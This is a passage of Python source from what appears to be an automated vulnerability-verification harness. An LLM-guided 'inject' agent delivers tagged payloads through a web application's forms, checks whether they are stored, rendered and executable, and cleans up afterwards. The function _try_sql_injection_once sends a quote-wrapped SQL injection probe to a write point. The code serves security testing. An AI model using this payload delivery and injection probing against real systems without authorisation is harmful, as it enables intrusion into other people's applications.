            "sinkLine": point["line"],
            "kind": "SqlWrite",
            "nodes": [{"file": point["file"], "line": point["line"]}],
            "params": [],
            "origin": "constraint",
        }
    info["write_point"] = point
    if not point["file"] or not point["line"]:
        info["error"] = "the write point is incomplete"
        return {"ok": False, "info": info}

    params = [str(item) for item in synthetic.get("params") or []]
    _, _, i1_verdict, text, _ = await _stage_i1_write_path(
        kernel=kernel,
        raw_slice=synthetic,
        sink="update",
        sink_file=point["file"],
        sink_line=point["line"],
        params=params,
        pair_hints=[],
        stages=stages,
        notes=notes,
        known={"table": table, "column": column},
    )
    if i1_verdict:
        info["error"] = f"I1 {i1_verdict}"
        return {"ok": False, "info": info}

    payload_template = notes.get("payload_request") or notes.get("request_template")
    entry_feedback = ""
    for entry_round in range(3):
        forms, _, column_params, page_url, i2_verdict = await _stage_i2_entry(
            kernel=kernel,
            base_url=base_url,
            sink="update",
            sink_file=point["file"],
            sink_line=point["line"],
            raw_slice=synthetic,
            text=text,
            params=params,
            verify_url=None,
            notes=notes,
            stages=stages,
            feedback=entry_feedback,
            prior="",
            constraint_task=_constraint_brief(constraint)
            or f"{table}.{column} = {value}",
        )
        info["entry_page"] = page_url
        if i2_verdict:
            info["error"] = f"I2 {i2_verdict}"
            return {"ok": False, "info": info}

        feedback = entry_feedback
        for _attempt in range(1):
            raw_template = notes.get("request_template")
            if payload_template is not None:
                notes["request_template"] = payload_template
            template: dict[str, Any] = (
                raw_template if isinstance(raw_template, dict) else {}
            )
            if not template:
                break
            plan = {
                "method": template.get("method") or "GET",
                "url": str(template.get("url") or ""),
                "query": dict(template.get("query") or {}),
                "params": dict(template.get("params") or {}),
                "account": str(template.get("account") or ""),
            }
            query_raw = plan["query"] if isinstance(plan["query"], dict) else {}
            body_raw = plan["params"] if isinstance(plan["params"], dict) else {}
            query_values = {str(k): str(v) for k, v in query_raw.items()}
            body_values = {str(k): str(v) for k, v in body_raw.items()}
            # The template names every concrete value; the local side
            # must not overwrite one of them with the constraint value.
            info["values"] = {**query_values, **body_values}
            info["query"] = dict(query_values)
            info["params"] = dict(body_values)
            info["action"] = plan["url"]
            info["fields"] = sorted(info["values"])
            token_account = str(plan.get("account") or "")
            # Read the page with the GET part of the plan only; a POST body is
            # not sent on this read.  Missing tokens are filled from the page.
            for name, token in (
                await _action_tokens(
                    kernel,
                    url=str(plan["url"]),
                    account=token_account,
                    params=query_values,
                )
            ).items():
                if name in query_values or name in body_values:
                    continue
                if str(plan["method"]).upper() == "GET":
                    query_values[name] = token
                else:
                    body_values[name] = token
            info["values"] = {**query_values, **body_values}
            info["query"] = dict(query_values)
            info["params"] = dict(body_values)
            info["fields"] = sorted(info["values"])
            request: dict[str, Any] = {"method": plan["method"], "url": plan["url"]}
            request["params"] = query_values
            if body_values:
                body = urlencode(body_values)
                request["body"] = body
                request["headers"] = {"Content-Type": "application/x-www-form-urlencoded"}
            if plan["account"]:
                request["account_label"] = str(plan["account"])
            evidence = await _run_constraint_action(
                kernel, case_id=case_id, point=point, request=request, notes=notes
            )
            info["probe"] = {
                "executed": evidence["executed"],
                "queries": evidence["queries"][:3],
            }
            if evidence["error"]:
                info["error"] = evidence["error"]
                info.setdefault("errors", []).append(evidence["error"])
                constraint["last_error"] = evidence["error"]
                feedback = evidence["feedback"]
                continue
            response = evidence["response"]
            account = str(plan.get("account") or "")
            if _login_wall(response):
                note = (
                    f"account {account!r} landed on the login page "
                    f"({response.get('final_url') or 'the login form'})"
                )
                session = (
                    get_runtime().store.find_session(account, base_url) if account else None
                )
                renewed = False
                if session is not None:
                    try:
                        await renew_session(str(session.get("id") or ""))
                        renewed = True
                    except ToolCallError as exc:
                        note += f"; logging in again failed: {exc}"
                if renewed:
                    evidence = await _run_constraint_action(
                        kernel, case_id=case_id, point=point, request=request, notes=notes
                    )
                    info["probe"] = {
                        "executed": evidence["executed"],
                        "queries": evidence["queries"][:3],
                    }
                    response = evidence["response"]
                    if _login_wall(response):
                        note += (
                            "; after logging in again the page still shows the login form"
                        )
                    else:
                        note += "; the session was renewed for this request"
                if _login_wall(response):
                    feedback = (
                        f"permission wall: {note}. Available accounts: "
                        f"{json.dumps(accounts, ensure_ascii=False)}. Pick the account this "
                        "action needs, or change the request."
                    )
                    info["permission"] = feedback
                    stage("I5", False, f"permission wall for {table}.{column}: {note}")
                    continue
            info["status"] = response.get("status")
            info["account"] = plan["account"]
            info["request"] = request
            info["response"] = {
                "status": info["status"],
                "final_url": response.get("final_url"),
                "body": str(response.get("body") or "")[:600],
            }
            notes.setdefault("constraint_evidence", []).append(
                {
                    "table": table,
                    "column": column,
                    "request": request,
                    "status": info["status"],
                    "executed": evidence["executed"],
                    "queries": evidence["queries"][:3],
                }
            )
            if not evidence["executed"]:
                stage(
                    "I5",
                    False,
                    f"WRITE_POINT_NOT_EXECUTED {point['file']}:{point['line']}",
                )
                entry_feedback = (
                    f"the statement at {point['file']}:{point['line']} did not execute "
                    f"for this request. request: {plan['method']} {plan['url']} "
                    f"values={json.dumps(info['values'], ensure_ascii=False)} "
                    f"account={plan['account']!r}. response: status={info['status']} "
                    f"final_url={response.get('final_url')!r} "
                    f"body={str(response.get('body') or '')[:400]!r}. the probe saw no "
                    "statement at that line.\n" + CONSTRAINT_RETRY_NOTICE
                )
                break
            info["entry"] = {
                "method": plan["method"],
                "url": plan["url"],
                "fields": sorted(info["values"]),
                "account": plan["account"],
            }
            info["path"] = {
                "entry": info["entry"],
                "nodes": [{"file": str(point.get("file")), "line": int(point.get("line") or 0)}],
                "sink": {
                    "file": str(point.get("file")),
                    "line": int(point.get("line") or 0),
                    "kind": "SqlWrite",
                },
                "params": sorted(info["values"]),
                "table": table,
                "column": column,
            }
            stage(
                "I5",
                True,
                f"the action for {table}.{column} reached the write point; acceptance decides",
            )
            return {"ok": True, "info": info}

        if entry_round < 2:
            entry_feedback = entry_feedback or (
                f"no request reached the statement at {point['file']}:"
                f"{point['line']}.\n" + CONSTRAINT_RETRY_NOTICE
            )
            continue
        break
    stage("I1", False, f"CONSTRAINT_UNSATISFIED {table}.{column}")
    info["error"] = info.get("error") or "no request reached the write point"
    return {"ok": False, "info": info}


async def _try_sql_injection_once(
    *,
    kernel: Kernel,
    case_id: str,
    info: dict[str, Any],
    tag: str,
    notes: dict[str, Any],
) -> None:
    """One SQL injection attempt on a proven constraint write point.

    It only proves whether the parameter reaches the executed statement as
    text; it never writes through the database directly.
    """
    action = str(info.get("action") or "")
    parameter = str(info.get("parameter") or "")
    values = dict(info.get("values") or {})
    point = dict(info.get("write_point") or {})
    if not (action and parameter and point.get("file")):
        return
    payload = "'" + tag + "'"
    values[parameter] = payload
    probe_output = f"sqli-{tag}.json"
    armed = False
    try:
        await kernel.call(
            "probe_arm",
            {
                "case_id": case_id,
                "targets": [{"file": point["file"], "line": int(point.get("line") or 0)}],
                "output": probe_output,
            },
        )
        armed = True
        response = await kernel.call(
            "probe_run",
            {
                "case_id": case_id,
                "url": action,
                "method": "POST",
                "body": urlencode(values),
                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                "capture_html": True,
                "account_label": str(info.get("account") or ""),
            },
        )
    except ToolCallError as exc:
        notes.setdefault("synthetic_sqli", []).append(
            {"write_point": point, "payload": payload, "error": str(exc)}
        )
        return
    finally:
        if armed:
            with contextlib.suppress(ToolCallError):
                await kernel.call("probe_disarm", {"case_id": case_id})
    response = response if isinstance(response, dict) else {}
    queries = response.get("queries") or []
    seen = any(tag in str(item.get("sql") or "") for item in queries)
    notes.setdefault("synthetic_sqli", []).append(
        {
            "write_point": point,
            "payload": payload,
            "status": response.get("status"),
            "parameter_reached_sql": seen,
            "queries": queries[:3],
        }
    )


async def _stage_i0_5_constraints(
    *,
    kernel: Kernel,
    case_id: str,
    target: dict[str, Any],
    sink_file: str,
    sink_line: int,
    text: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> tuple[list[dict[str, str]], str]:
    """I0.5 Extra constraints: the row is in the database but not on the page.

    The read page worked for the trigger run, so the difference is state.  The
    model reads the raw probe output of both runs and decides which conditions
    are missing; local code only validates what comes back.
    """
    attempts = int(notes.get("i0_5_attempts") or 0)
    if attempts >= 3:
        stages.append(StageRecord(stage="I0.5", ok=False, note="I0_5_EXHAUSTED: three rounds already"))
        return [], "I0_5_EXHAUSTED"
    notes["i0_5_attempts"] = attempts + 1

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    accepted: list[list[dict[str, str]]] = []

    def _accept(reply: dict[str, Any]) -> tuple[bool, str]:
        found = accept_constraints(reply)
        if not found:
            return False, (
                "give at least one constraint as {kind: request|sql, "
                "constraint, read_point: \"file:line\", why}; for kind=sql also "
                "name table, column and the value the row needs"
            )
        accepted.append(found)
        return True, ""

    raw_read_sql: Any = notes.get("read_sql")
    if isinstance(raw_read_sql, list):
        trigger_read_sql = "; ".join(str(item) for item in raw_read_sql)
    else:
        trigger_read_sql = str(raw_read_sql or "")
    evidence = evidence_text(
        trigger_read_sql=trigger_read_sql,
        trigger_rows=notes.get("read_rows") or [],
        write_statements=write_statements(notes),
        probe_queries=(notes.get("i6_probe") or {}).get("queries") or [],
        tag=str(notes.get("attempt_tag") or ""),
    )
    read_slice = notes.get("read_slice") or {}
    slice_text = json.dumps(
        {
            key: read_slice.get(key)
            for key in ("kind", "chain", "sinkFile", "sinkLine", "sinkCode", "params")
            if read_slice.get(key) not in (None, "", [], {})
        },
        ensure_ascii=False,
    )
    context_parts = [
        f"sink: {sink_file}:{sink_line}",
        "trigger read slice: " + slice_text,
        "raw probe output of both runs:" + chr(10) + evidence,
    ]
    carried = notes.get("payload_write_sql") or []
    if carried:
        lines = ["the write request that stored the payload (raw):"]
        for item in carried:
            lines.append(
                f"- {item.get('sql')} [last_insert_id={item.get('last_insert_id')} "
                f"affected={item.get('affected_rows')}]"
            )
        context_parts.append(chr(10).join(lines))
    tag_rows = (notes.get("i6_probe") or {}).get("tag_rows") or []
    if tag_rows:
        context_parts.append(
            "rows that contain the tag (raw):"
            + chr(10)
            + json.dumps(tag_rows[:3], ensure_ascii=False, default=str)
        )
    write_probe = notes.get("i5_write_probe") or {}
    write_probe_rows = write_probe.get("tag_rows") or []
    write_ids: list[str] = []
    for query in write_probe.get("queries") or []:
        write = query.get("write") or {}
        if not write:
            continue
        write_ids.append(
            "write point executed "
            + str(query.get("sql") or "")[:400]
            + " [last_insert_id="
            + str(query.get("last_insert_id"))
            + " affected="
            + str(query.get("affected_rows"))
            + "]"
        )
    if write_ids or write_probe_rows:
        block = ["the I5 write point (raw):"] + write_ids
        if write_probe_rows:
            block.append(
                "rows that carry the tag:"
                + chr(10)
                + json.dumps(write_probe_rows[:3], ensure_ascii=False, default=str)
            )
        context_parts.append(chr(10).join(block))
    previous = [str(item) for item in notes.get("i0_5_previous") or []]
    if previous:
        context_parts.append("constraints tried before (still hidden):" + chr(10) + chr(10).join(previous))
    context_parts.append("source around the sink:" + chr(10) + text)
    await run_investigation(
        LlmClient.from_env(),
        call,
        agent="inject",
        stage="I0.5 extra constraints",
        task=(
            "The row this case wrote is in the database but the read page does "
            "not show it, while the same page did show the trigger run's row. "
            "Compare the two runs' raw evidence, the slice and the source, and "
            "name the conditions that must additionally hold for the row to be "
            "rendered. Return constraints that a real request or a real "
            "application action can satisfy; they must not write the sink column "
            "directly."
        ),
        context=chr(10).join(context_parts),
        tools=[
            "source_read",
            "source_grep",
            "db_read",
            "db_schema",
            "trace_run",
            "trace_diff",
            "http_request",
        ],
        submit_schema=(
            '{"constraints": [{"kind": "request|sql", "constraint": "<what must '
            'hold>", "read_point": "<file:line of the read query>", "table": '
            '"<table when kind=sql>", "column": "<column>", "wanted": "<value>", '
            '"action": "<how a user satisfies it>", "why": "<evidence>"}]}'
        ),
        validate=_accept,
        notes=notes,
        prior=prior_facts(notes, db=True),
    )
    constraints = accepted[-1] if accepted else []
    stages.append(
        StageRecord(
            stage="I0.5",
            ok=bool(constraints),
            note=f"{len(constraints)} extra constraints for {sink_file}:{sink_line}",
        )
    )
    notes["i0_5_constraints"] = constraints
    if constraints:
        notes.setdefault("i0_5_previous", []).extend(
            item["constraint"] for item in constraints
        )
    return constraints, ""


def _reuse_payload(payload: str) -> str:
    """Take the proven payload as it ran; local code only adds the tag slot."""
    return payload if TAG_SLOT in payload else payload + TAG_SLOT


async def _run_inject(
    raw_slice: dict[str, Any],
    base_url: str,
    payload_base: str = DEFAULT_PAYLOAD,
    budget: int = 100,
    client: ToolClient | None = None,
    cleanup: bool = True,
    pair_hints: list[dict[str, Any]] | None = None,
    verify_url: str | None = None,
    read_payload: str = "",
    verify_entry: dict[str, Any] | None = None,
    verify_values: dict[str, str] | None = None,
    read_sql: str | list[str] = "",
    read_trace: dict[str, Any] | None = None,
    read_slice: dict[str, Any] | None = None,
    payload_constraints: dict[str, Any] | None = None,
    slice_id: str | None = None,
    learning: dict[str, Any] | None = None,
    read_target: dict[str, Any] | None = None,
    constraint_plan: dict[str, Any] | None = None,
    pair_candidates: dict[str, list[dict[str, Any]]] | None = None,
    flow: dict[str, Any] | None = None,
    feedback: str = "",
    shape_hint: str = "",
    copy_paths: list[dict[str, Any]] | None = None,
    copy_only: bool = False,
    chain_steps: list[dict[str, Any]] | None = None,
    chain_only: bool = False,
    run_id: str = "",
    read_slice_id: str = "",
) -> InjectResult:
    kernel = Kernel(
        profile="inject", budget=budget, client=client or LocalToolClient(profile="inject")
    )
    kernel.slice_id = slice_id
    result = InjectResult(case_id="", verdict="ENV_ERROR")
    stages = result.stages
    notes = result.notes
    if read_sql:
        notes["read_sql"] = read_sql
        if read_slice:
            notes["read_slice"] = read_slice
    if read_trace:
        notes["read_trace"] = read_trace
    if read_slice:
        notes["read_slice"] = read_slice
    if flow:
        notes["flow_id"] = str(flow.get("flow_id") or "")
        notes["flow_class"] = str(flow.get("sink_class") or "")
    if run_id:
        notes["run_id"] = run_id
    if read_slice_id:
        notes["read_slice_id"] = read_slice_id

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    sink = str(raw_slice.get("sink") or raw_slice.get("sinkCode") or "")
    sink_file = str(raw_slice.get("sinkFile") or (sink.split(":", 1)[0] if ":" in sink else ""))
    line_match = re.search(r":(\d+)", sink)
    sink_line = int(line_match.group(1)) if line_match else int(raw_slice.get("sinkLine") or 0)
    notes["sink_file"] = sink_file
    read_file = str((read_target or {}).get("file") or "")
    read_line = int((read_target or {}).get("line") or 0)
    if read_file or read_line:
        notes["read_target"] = {"file": read_file, "line": read_line}
    params = [str(p) for p in raw_slice.get("params") or []]
    if not params:
        for source in raw_slice.get("sources") or []:
            if source.get("param"):
                params.append(str(source["param"]))
    tag = _tag()
    notes.update({"tag": tag, "sink": f"{sink_file}:{sink_line}"})

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    # ---- I0 Baseline: page does not contain new tag, and no residue in DB ----
    result.case_id, baseline_failure = await _stage_i0_baseline(
        kernel=kernel,
        base_url=base_url,
        tag=tag,
        raw_slice=raw_slice,
        sink=sink,
        sink_file=sink_file,
        sink_line=sink_line,
        stages=stages,
    )
    _stage_trace(notes, "I0", "baseline asserted", baseline_failure)
    if baseline_failure:
        result.verdict = baseline_failure
        return await _finish(kernel, result, cleanup=False)

    # ---- I1 Write path symbolic: find INSERT target in source ----
    target, params, path_failure, text, source = await _stage_i1_write_path(
        kernel=kernel,
        raw_slice=raw_slice,
        sink=sink,
        sink_file=sink_file,
        sink_line=sink_line,
        params=params,
        pair_hints=pair_hints or [],
        stages=stages,
        notes=notes,
    )
    _stage_trace(notes, "I1", "target resolved" if target else "no target", path_failure)
    if path_failure:
        result.verdict = path_failure
        return await _finish(kernel, result)
    assert target is not None

    schema_text = ""
    try:
        brief = await fetch_brief(
            call, str(target["table"]), payload_columns=list(target["columns"])
        )
    except (ToolCallError, ValueError) as exc:
        notes["schema_brief_error"] = str(exc)
    else:
        schema_text = render_brief(brief)
        notes["schema_brief"] = brief.to_dict()

    # ---- I2 Entry reconstruction: locate the page, then read its form ----
    forms, candidates, column_params, base_url, entry_failure = await _stage_i2_entry(
        kernel=kernel,
        base_url=base_url,
        sink=sink,
        sink_file=sink_file,
        sink_line=sink_line,
        raw_slice=raw_slice,
        text=text,
        params=params,
        verify_url=verify_url,
        notes=notes,
        stages=stages,
    )
    _stage_trace(notes, "I2", base_url, entry_failure)
    if entry_failure:
        result.verdict = entry_failure
        return await _finish(kernel, result)
    if isinstance(notes.get("request_template"), dict):
        notes["payload_request"] = notes["request_template"]
    if isinstance(target, dict):
        notes["payload_target"] = dict(target)

    # ---- I3 Length budget: pick the widest writable column that fits the payload ----
    if read_payload and not feedback and not shape_hint:
        payload = _reuse_payload(read_payload)
        widths: dict[str, int | None] = {}
        column_limits: dict[str, str] = {}
        sink_class = sink_class_for(str(raw_slice.get("kind") or "Xss"))
        constraints: dict[str, Any] = dict(payload_constraints or {})
        stage("I3", True, "reused the payload that already ran in the trigger")
        notes["payload_reused"] = True
    else:
        payload, widths, column_limits, sink_class, constraints = await _stage_i3_payload(
            kernel=kernel,
            target=target,
            payload_base=payload_base,
            tag=tag,
            payload_constraints=payload_constraints,
            raw_slice=raw_slice,
            learning=learning,
            feedback=feedback,
            shape_hint=shape_hint,
            text=text,
            notes=notes,
            stages=stages,
    )

    if not payload:
        result.verdict = "ENV_ERROR"
        notes["error"] = "I3 produced no payload"
        _stage_trace(notes, "I3", "no payload crafted", "ENV_ERROR")
        return await _finish(kernel, result)

    # ---- I4 Intersect: field and column that fit the payload ----
    # I4 is retired: the request template names the value's place, so local code
    # no longer intersects form fields with columns. The function is kept for
    # reference but is never called.
    # state = await _stage_i4_intersect(
    #     kernel=kernel,
    #     target=target,
    #     tag=tag,
    #     candidates=candidates,
    #     column_params=column_params,
    #     widths=widths,
    #     payload=payload,
    #     forms=forms,
    #     source=source,
    #     notes=notes,
    #     result=result,
    #     stages=stages,
    # )
    state: dict[str, Any] = {
        "kernel": kernel,
        "case_id": result.case_id,
        "tag": tag,
        "pending": False,
        "parents": [],
        "snapshots": {},
        "table": str(target.get("table") or ""),
        "column": str(target.get("column") or ""),
    }
    template_info = notes.get("entry_template")
    holder = (
        str(template_info.get("field") or "")
        if isinstance(template_info, dict)
        else ""
    )
    field_name = holder or (candidates[0] if candidates else str(target.get("column") or ""))
    form = forms[0] if forms else _Form(
        action=str(notes.get("write_url") or base_url),
        method="POST",
        fields={field_name: payload},
        types={},
    )
    state["form"] = form
    state["field_name"] = field_name
    _ACTIVE_CLEANUP.set(state)

    # ---- I5 delivery: use the application's own form ----
    delivery, submitted, payload, delivery_failure = await _stage_i5_deliver(
        kernel=kernel,
        case_id=result.case_id,
        base_url=base_url,
        target=target,
        tag=tag,
        payload=payload,
        form=form,
        forms=forms,
        field_name=field_name,
        source=source,
        sink_file=sink_file,
        sink_line=sink_line,
        read_file=read_file,
        read_line=read_line,
        verify_url=verify_url,
        text=text,
        schema_text=schema_text,
        widths=widths,
        column_limits=column_limits,
        feedback=feedback,
        copy_only=copy_only,
        copy_paths=copy_paths,
        chain_only=chain_only,
        chain_steps=chain_steps,
        state=state,
        notes=notes,
        stages=stages,
    )
    _stage_trace(notes, "I5", "submitted" if submitted else "not submitted", delivery_failure)
    if delivery_failure:
        result.verdict = delivery_failure
        return await _finish(kernel, result)
    if delivery is not None and delivery.last is not None and delivery.last.tag:
        tag = delivery.last.tag
        notes["attempt_tag"] = tag
        state["tags"] = list(notes.get("attempt_tags") or [])
        raw = (delivery.last.extra or {}).get("raw") or {}
        carried = [
            {
                "sql": str(query.get("sql") or ""),
                "last_insert_id": query.get("last_insert_id"),
                "affected_rows": query.get("affected_rows"),
                "write": query.get("write") or {},
            }
            for query in raw.get("queries") or []
            if tag in str(query.get("sql") or "")
        ]
        if carried:
            notes["payload_write_sql"] = carried

    # ---- I5.5 database constraints: replay the branch conditions trigger found ----
    constraint_failure = await _stage_i5_5_constraints(
        kernel=kernel,
        case_id=result.case_id,
        base_url=base_url,
        target=target,
        tag=tag,
        constraint_plan=constraint_plan,
        notes=notes,
        stages=stages,
    )
    _stage_trace(notes, "I5.5", "constraints replayed", constraint_failure)
    if constraint_failure:
        result.verdict = constraint_failure
        return await _finish(kernel, result)

    # ---- I6 tri-state acceptance: in DB / on page / executable ----
    verdict = await _stage_i6_accept(
        kernel=kernel,
        case_id=result.case_id,
        target=target,
        tag=tag,
        payload=payload,
        form=form,
        flow=flow,
        raw_slice=raw_slice,
        verify_url=verify_url,
        verify_entry=verify_entry,
        verify_values=verify_values,
        submitted=submitted,
        delivery=delivery,
        read_file=read_file,
        read_line=read_line,
        sink_class=sink_class,
        constraints=constraints,
        text=text,
        notes=notes,
        stages=stages,
    )

    _stage_trace(notes, "I6", f"tag_in_db={notes.get('tag_in_db')} tag_in_page={notes.get('tag_in_page')} executable={notes.get('executable')}", verdict)

    # ---- I0.5 extra constraints: the row is stored but the page filters it ----
    kernel.reset_budget()
    notes["i0_5_budget_reset"] = True
    rounds = 0
    while verdict == "WRITTEN_NOT_VISIBLE" and rounds < 3:
        rounds += 1
        _stage_trace(notes, "I0.5", f"round {rounds}: deriving extra constraints", verdict)
        found, failure = await _stage_i0_5_constraints(
            kernel=kernel,
            case_id=result.case_id,
            target=target,
            sink_file=sink_file,
            sink_line=sink_line,
            text=text,
            notes=notes,
            stages=stages,
        )
        if failure or not found:
            _stage_trace(notes, "I0.5", "no extra constraint", failure or "none found")
            break
        _stage_trace(notes, "I0.5", f"found {len(found)} constraints: " + "; ".join(item["constraint"] for item in found))
        request_params: dict[str, str] = {}
        sql_items: list[dict[str, str]] = []
        for item in found:
            if item.get("kind") == "request":
                request_params.update(_params_from_constraint(item))
            else:
                sql_items.append(item)
        if sql_items:
            from tia.dom.pairing_agent import respond as respond_pairing
            from tia.inf.runtime import get_runtime

            notes.setdefault("i0_5_sql_constraints", []).extend(sql_items)
            read_point = str(sql_items[0].get("read_point") or "")
            if read_point:
                notes["i0_5_read_probe"] = await _probe_read_point(
                    kernel,
                    case_id=result.case_id,
                    url=str(verify_url or base_url),
                    read_point=read_point,
                    account=str(notes.get("account") or ""),
                )
            store = get_runtime().store
            run_id = str(notes.get("run_id") or "")
            read_slice_id = str(notes.get("read_slice_id") or "")
            accounts = public_catalog(get_runtime().settings.accounts_path)
            unresolved = ""
            for index, item in enumerate(sql_items[:3], start=1):
                # Keep everything I0.5 said about this constraint.  Projecting
                # it down to a few keys drops the row/action it wrote into
                # "why", and I2 then invents the row again.
                constraint: dict[str, Any] = dict(item)
                constraint.update(
                    {
                        "constraint_id": f"i0.5-{index}",
                        "requirement": str(
                            item.get("requirement") or item.get("constraint") or ""
                        ),
                        "table": str(item.get("table") or ""),
                        "column": str(item.get("column") or ""),
                        "value": str(item.get("wanted") or item.get("value") or ""),
                        "predicate": str(item.get("constraint") or ""),
                        "read_point": item.get("read_point")
                        if isinstance(item.get("read_point"), dict)
                        else None,
                        "sql": str(item.get("sql") or ""),
                    }
                )
                write_candidates: list[dict[str, Any]] = []
                if run_id and read_slice_id:
                    request_id = store.add_pair_request(
                        run_id=run_id,
                        read_slice_id=read_slice_id,
                        kind="constraint",
                        table=constraint["table"],
                        column=constraint["column"],
                        op="set",
                        value=constraint["requirement"] or constraint["value"],
                        direction="constraint",
                    )
                    await respond_pairing(store, run_id)
                    row = store.get_pair_request(request_id) or {}
                    for candidate in (row.get("candidates") or [])[:3]:
                        other = store.get_slice(str(candidate.get("write_slice_id") or ""))
                        if other is not None:
                            chosen = dict(other["slice"])
                            chosen["slice_id"] = str(other.get("id") or "")
                            write_candidates.append(chosen)
                applied: dict[str, Any] = {"ok": False, "info": {}}
                tried: list[str] = []
                attempt_slices: list[dict[str, Any] | None] = list(write_candidates) or [None]
                for write_slice in attempt_slices:
                    applied = await _apply_constraint_via_entry(
                        kernel=kernel,
                        case_id=result.case_id,
                        base_url=base_url,
                        constraint=constraint,
                        read_point=constraint.get("read_point")
                        if isinstance(constraint.get("read_point"), dict)
                        else None,
                        target=target,
                        tag=tag,
                        notes=notes,
                        stages=stages,
                        accounts=accounts,
                        write_slice=write_slice,
                    )
                    tried.append(
                        "static"
                        if write_slice is None
                        else str(write_slice.get("slice_id") or "")
                    )
                    if applied.get("ok"):
                        break
                info = dict(applied.get("info") or {})
                info["tried_write_slices"] = tried
                notes.setdefault("constraint_steps", []).append(info)
                if not applied.get("ok"):
                    unresolved = str(
                        constraint.get("requirement") or "a constraint"
                    )[:200]
                    break
                point = dict(info.get("write_point") or {})
                if run_id and point.get("file"):
                    path = dict(info.get("path") or {})
                    synthetic = {
                        "slice_id": f"cs-{tag}-{constraint['constraint_id']}".replace(".", "_"),
                        "sinkFile": str(point.get("file") or ""),
                        "sinkLine": int(point.get("line") or 0),
                        "kind": "SqlWrite",
                        "origin": "constraint",
                        "entry": path.get("entry") or {},
                        "nodes": path.get("nodes")
                        or [{"file": point.get("file"), "line": point.get("line")}],
                        "params": list(path.get("params") or [info.get("parameter") or ""]),
                        "table": str(constraint.get("table") or ""),
                        "columns": [str(constraint.get("column") or "")],
                        "evidence": {
                            "request": info.get("values"),
                            "observed": info.get("observed"),
                            "write_point": point,
                        },
                    }
                    ids = store.seed_slices(run_id, [synthetic], order_mode="second")
                    notes.setdefault("synthetic_write_slices", []).extend(ids)
                    await _try_sql_injection_once(
                        kernel=kernel,
                        case_id=result.case_id,
                        info=info,
                        tag=tag,
                        notes=notes,
                    )
            if unresolved:
                _stage_trace(notes, "I0.5", f"CONSTRAINT_UNSATISFIED {unresolved}")
                result.verdict = "CONSTRAINT_UNSATISFIED"
                break
            _stage_trace(
                notes,
                "I0.5",
                f"{len(sql_items)} sql constraints sent through the app entry; I6 decides",
            )
        if not request_params and not sql_items:
            break
        merged_values = dict(verify_values or {})
        merged_values.update(request_params)
        verify_values = merged_values
        notes["i0_5_request_params"] = request_params
        verdict = await _stage_i6_accept(
            kernel=kernel,
            case_id=result.case_id,
            target=target,
            tag=tag,
            payload=payload,
            form=form,
            flow=flow,
            raw_slice=raw_slice,
            verify_url=verify_url,
            verify_entry=verify_entry,
            verify_values=verify_values,
            submitted=submitted,
            delivery=delivery,
            read_file=read_file,
            read_line=read_line,
            sink_class=sink_class,
            constraints=constraints,
            text=text,
            notes=notes,
            stages=stages,
        )

    # ---- I7 cleanup: delete self-generated data, keep change record for rollback ----
    await _stage_i7_cleanup(
        kernel=kernel,
        state=state,
        result=result,
        cleanup=cleanup,
        tag=tag,
        column=str(target.get("column") or ""),
        stages=stages,
        notes=notes,
    )

    result.verdict = verdict
    return await _finish(kernel, result)


async def run_inject(
    raw_slice: dict[str, Any],
    base_url: str,
    payload_base: str = DEFAULT_PAYLOAD,
    budget: int = 100,
    client: ToolClient | None = None,
    cleanup: bool = True,
    pair_hints: list[dict[str, Any]] | None = None,
    read_payload: str = "",
    verify_url: str | None = None,
    verify_entry: dict[str, Any] | None = None,
    verify_values: dict[str, str] | None = None,
    read_sql: str | list[str] = "",
    read_trace: dict[str, Any] | None = None,
    read_slice: dict[str, Any] | None = None,
    payload_constraints: dict[str, Any] | None = None,
    slice_id: str | None = None,
    learning: dict[str, Any] | None = None,
    read_target: dict[str, Any] | None = None,
    constraint_plan: dict[str, Any] | None = None,
    pair_candidates: dict[str, list[dict[str, Any]]] | None = None,
    flow: dict[str, Any] | None = None,
    feedback: str = "",
    shape_hint: str = "",
    copy_paths: list[dict[str, Any]] | None = None,
    copy_only: bool = False,
    chain_steps: list[dict[str, Any]] | None = None,
    chain_only: bool = False,
    run_id: str = "",
    read_slice_id: str = "",
) -> InjectResult:
    """Run the inject agent and always remove the rows it wrote through the app.

    Every early return already cleans up; this wrapper is the guard for paths
    that raise instead of returning (a killed request, a non-tool error).
    """
    token = _ACTIVE_CLEANUP.set(None)
    try:
        return await _run_inject(
            raw_slice,
            base_url,
            payload_base=payload_base,
            budget=budget,
            client=client,
            cleanup=cleanup,
            pair_hints=pair_hints,
            read_payload=read_payload,
            verify_url=verify_url,
            verify_entry=verify_entry,
            verify_values=verify_values,
            payload_constraints=payload_constraints,
            read_sql=read_sql,
            read_trace=read_trace,
            read_slice=read_slice,
            slice_id=slice_id,
            learning=learning,
            read_target=read_target,
            constraint_plan=constraint_plan,
            pair_candidates=pair_candidates,
            flow=flow,
            feedback=feedback,
            shape_hint=shape_hint,
            copy_paths=copy_paths,
            copy_only=copy_only,
            chain_steps=chain_steps,
            chain_only=chain_only,
            run_id=run_id,
            read_slice_id=read_slice_id,
        )
    finally:
        state = _ACTIVE_CLEANUP.get()
        if cleanup and state and state.get("pending"):
            with contextlib.suppress(Exception):
                await _cleanup_tagged_rows(state["kernel"], state)
        if state and state.get("locks") is not None:
            with contextlib.suppress(Exception):
                state["locks"].release()
        _ACTIVE_CLEANUP.reset(token)


async def _finish(kernel: Kernel, result: InjectResult, cleanup: bool = True) -> InjectResult:
    state = _ACTIVE_CLEANUP.get()
    if cleanup and state and state.get("pending") and state.get("kernel") is kernel:
        result.residue = await _cleanup_tagged_rows(kernel, state)
        state["pending"] = result.residue != 0
        result.notes["cleanup"] = {"residue": result.residue, "tag": state.get("tag")}
        result.stages.append(
            StageRecord("I7", result.residue == 0, f"cleanup tag={state.get('tag')} residue={result.residue}")
        )
    if result.case_id:
        record_case(
            get_runtime().store,
            {"sinkFile": str(result.notes.get("sink_file") or "")},
            str(result.verdict),
            result.notes,
        )
    if result.case_id:
        get_runtime().store.set_case_verdict(result.case_id, str(result.verdict), ceiling="EXECUTABLE")
